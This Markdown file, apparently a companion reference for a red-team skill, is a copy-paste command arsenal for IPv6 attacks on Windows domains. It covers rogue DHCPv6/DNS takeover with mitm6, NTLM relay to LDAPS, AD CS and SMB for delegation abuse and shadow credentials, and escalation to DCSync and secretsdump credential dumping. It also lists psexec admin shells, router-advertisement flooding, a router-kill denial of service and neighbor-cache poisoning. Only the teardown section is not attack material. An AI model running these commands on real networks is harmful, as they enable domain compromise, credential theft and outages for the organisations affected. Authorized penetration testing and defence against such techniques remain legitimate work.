# IPv6 Attack Command Arsenal — `godmode-ipv6-attacks`

Exhaustive, copy-paste command set for authorized dual-stack red-team work. `SKILL.md` carries the methodology and the curated subset; this file is the long tail. Pick by phase (recon → DHCPv6/DNS takeover → RA/SLAAC → relay outcome) and by OPSEC posture (`mitm6` scoped DHCPv6 = quiet; THC-IPV6 RA flooding = loud/disruptive). Replace `corp.local`, `dc01.corp.local`, `eth0`, `DC_IP`, `ATTACKER6` (your fe80/global v6) as needed.

Legend: **quiet** = scoped DHCPv6 answer, no L2 flooding; **loud** = RA/NA flooding, segment-wide disruption risk.

---

## 1. Recon — is the segment dual-stack and undefended?

```bash
# Passive: watch for RA (ICMPv6 134), RS (133), DHCPv6 (UDP 547 server / 546 client)
sudo tcpdump -i eth0 -nn 'icmp6 or (udp and (port 546 or port 547))'
# You WANT to see: clients soliciting DHCPv6/RS, and NO legitimate server replying.
# Enumerate IPv6-speaking hosts via all-nodes / all-routers multicast
ping6 -c 3 ff02::1%eth0        # all nodes
ping6 -c 3 ff02::2%eth0        # all routers (existing legit routers answer)
# THC-IPV6 recon
sudo atk6-dump_router6 eth0    # existing routers + their RA options (prefix, RDNSS, flags)
sudo atk6-alive6 eth0          # live IPv6 hosts (NS/NA probing)
sudo atk6-passive_discovery6 eth0   # passively learn hosts from their traffic
# Map v6 neighbors already learned
ip -6 neigh show
# Is a WebClient / WebDAV service running (enables HTTP->relay coercion paths)?
nxc smb 10.0.0.0/24 -u user -p pass -M webdav      # WebClient running = coercible to HTTP
```

Decision from recon:
- Clients soliciting DHCPv6 + no server answering → `mitm6` wins.
- Legit DHCPv6 server present → your Advertise races theirs; still often wins (first-reply), but noisier.
- RA Guard / DHCPv6 Guard at the switch → rogue frames dropped; fall back to IPv4 (`godmode-relay-poisoning`).

---

## 2. mitm6 — rogue DHCPv6 + rogue DNS (core, quiet)

```bash
# Scope tightly: only spoof DNS for the target domain (less disruption, less noise)
sudo mitm6 -d corp.local
# Add interface + surgical allow/deny lists
sudo mitm6 -i eth0 -d corp.local --ignore-nofqdn
sudo mitm6 -i eth0 -d corp.local -hw ws01.corp.local -hb ws02.corp.local   # host allowlist / blocklist (FQDN)
# Only answer one client — surgical, lowest footprint. --host-allowlist (-hw) matches the FQDN the
#   client sends in its DHCPv6 request, not a MAC; add --ignore-nofqdn to skip clients that send none
sudo mitm6 -i eth0 -d corp.local --host-allowlist ws01.corp.local --ignore-nofqdn
# Relay DNS for multiple domains / match the DNS suffix handed to clients
sudo mitm6 -i eth0 -d corp.local -d dev.corp.local
```

Key flags: `-d` scopes which DNS suffixes you answer (surgical = quiet); `--ignore-nofqdn` avoids answering short/WPAD-unrelated names; `-hw/-hb` allow/deny-list hosts so you don't disrupt the whole segment. Always time-box `mitm6` — left running it degrades IPv6 for everyone.

---

## 3. ntlmrelayx — the relay target matrix (start FIRST, before mitm6)

```bash
# LDAPS relay -> RBCD (grant a controlled computer rights over the relayed machine)
ntlmrelayx.py -6 -t ldaps://dc01.corp.local -wh wpad.corp.local --delegate-access
# LDAPS relay -> Shadow Credentials (add msDS-KeyCredentialLink, then PKINIT)
ntlmrelayx.py -6 -t ldaps://dc01.corp.local -wh wpad.corp.local --shadow-credentials --shadow-target 'victim$'
# LDAP(S) relay -> read-only intel (safest PoC): dump LAPS / gMSA / ADCS / full directory
ntlmrelayx.py -6 -t ldaps://dc01.corp.local -wh wpad.corp.local --dump-laps --dump-gmsa --dump-adcs
# Relay to AD CS HTTP web enrollment (ESC8) -> machine/DC cert -> PKINIT -> DCSync
ntlmrelayx.py -6 -t http://adcs01.corp.local/certsrv/certfnsh.asp -wh wpad.corp.local --adcs --template DomainController
# Relay to SMB (only where target signing is NOT required) -> SAM dump / exec (gate exec)
ntlmrelayx.py -6 -tf relay_targets.txt -wh wpad.corp.local -smb2support
# Interactive SMB client session on the relayed auth
ntlmrelayx.py -6 -t smb://target.corp.local -wh wpad.corp.local -smb2support -i
# Serve a self-contained WPAD payload to coerce proxy auth broadly
ntlmrelayx.py -6 -t ldaps://dc01.corp.local -wh wpad.corp.local --wpad-host wpad.corp.local
```

Flags: `-6` = IPv6 sockets; `-wh <host>` serves the WPAD file (coaxes proxy auth → more captures); `-t`/`-tf` single/target-file; `--delegate-access` writes `msDS-AllowedToActOnBehalfOfOtherIdentity`; `--shadow-credentials` writes `msDS-KeyCredentialLink`. LDAP relay fails if the DC enforces LDAP signing (389) + channel binding/EPA (636) — pivot to ADCS/ESC8.

---

## 4. Escalate via the delegation primitive

```bash
# After RBCD is set on TARGET$ via a computer account you control (ATTACKER$):
getST.py -spn cifs/target.corp.local -impersonate Administrator 'corp.local/ATTACKER$:password' -dc-ip DC_IP
export KRB5CCNAME=Administrator.ccache
nxc smb target.corp.local -k --use-kcache                 # validate (gate any exec)
psexec.py -k -no-pass target.corp.local                   # local admin shell (gate)

# After Shadow Credentials on victim$ -> PKINIT with the added key
certipy auth -pfx victim.pfx -dc-ip DC_IP                 # -> TGT + NT hash

# After ESC8 DC cert -> auth as DC$ -> DCSync (GATE — forces krbtgt reset to remediate)
certipy auth -pfx dc01.pfx -dc-ip DC_IP
secretsdump.py -k -no-pass dc01.corp.local
```

---

## 5. RA spoofing / SLAAC (THC-IPV6) — LOUD, disruptive, use sparingly

```bash
# Flood rogue Router Advertisements (can degrade the whole segment — scope/target it)
sudo atk6-fake_router6 eth0 2001:db8:dead:beef::/64
# RA with RDNSS option -> push yourself as DNS (RFC 8106 clients) to ONE client
sudo atk6-fake_router26 -D <client_mac> eth0
# Kill a legitimate router (DoS its RAs) so clients prefer yours — DESTRUCTIVE, rarely in scope
sudo atk6-kill_router6 eth0 '<legit_router_v6>' '*'
# NA spoofing to poison a specific neighbor cache (v6 equivalent of ARP spoof)
sudo atk6-fake_advertise6 eth0 <victim_v6> <target_v6>
# Redirect6 (ICMPv6 redirect) to insert yourself on-path for one destination
sudo atk6-redir6 eth0 <victim> <orig_router> <new_router(you)> <target>
```

Prefer `mitm6`'s DHCPv6 approach over RA flooding: it is quieter, scoped, and far less likely to cause an outage. Use RA only when DHCPv6 is filtered but RA Guard is absent.

---

## 6. DHCPv6 standalone / scapy (bespoke)

```bash
# scapy: craft a DHCPv6 Advertise/Reply if you need behavior mitm6 doesn't expose
# (RECONFIGURE-free, single-client; useful for labs / detection tuning)
python3 -c "from scapy.all import *; print('build DHCP6_Advertise with DNS=ATTACKER6')"
# THC DHCPv6 flooding (exhaust / race a legit server) — LOUD
sudo atk6-flood_dhcpc6 eth0
```

---

## 7. Teardown (always)

```bash
# 1. Stop the rogue servers
#    Ctrl-C mitm6 ; Ctrl-C ntlmrelayx ; stop any THC flooders
# 2. Clients recover DNS/addr at next DHCPv6 renew; force it where you can, or wait out the lease
# 3. REVERT every directory write you made:
#    RBCD:    clear msDS-AllowedToActOnBehalfOfOtherIdentity on the target computer
bloodyAD -u user -p pass -d corp.local --host DC_IP remove rbcd TARGET$ ATTACKER$
#    Shadow Credentials: remove ONLY the key you added, by its DeviceID (logged when added, or
#    shown by `certipy shadow list`). `shadow clear` wipes every msDS-KeyCredentialLink value,
#    including legitimate Windows Hello for Business / device keys -- never use it in teardown.
certipy shadow remove -u user@corp.local -p pass -account 'victim$' -device-id <DEVICE_ID> -dc-ip DC_IP
#    or: pywhisker -d corp.local -u user -p pass --target 'victim$' --action remove --device-id <DEVICE_ID>
#    ESC8 cert: revoke the issued certificate at the CA
# 4. Log every artifact (attribute, object, cert serial, ccache) in the cleanup record.
```

---

## 8. Quick clock / Kerberos hygiene

```bash
sudo ntpdate DC_IP || sudo rdate -n DC_IP    # skew >5 min breaks PKINIT/getST
export KRB5CCNAME=/tmp/relay.ccache
klist
```
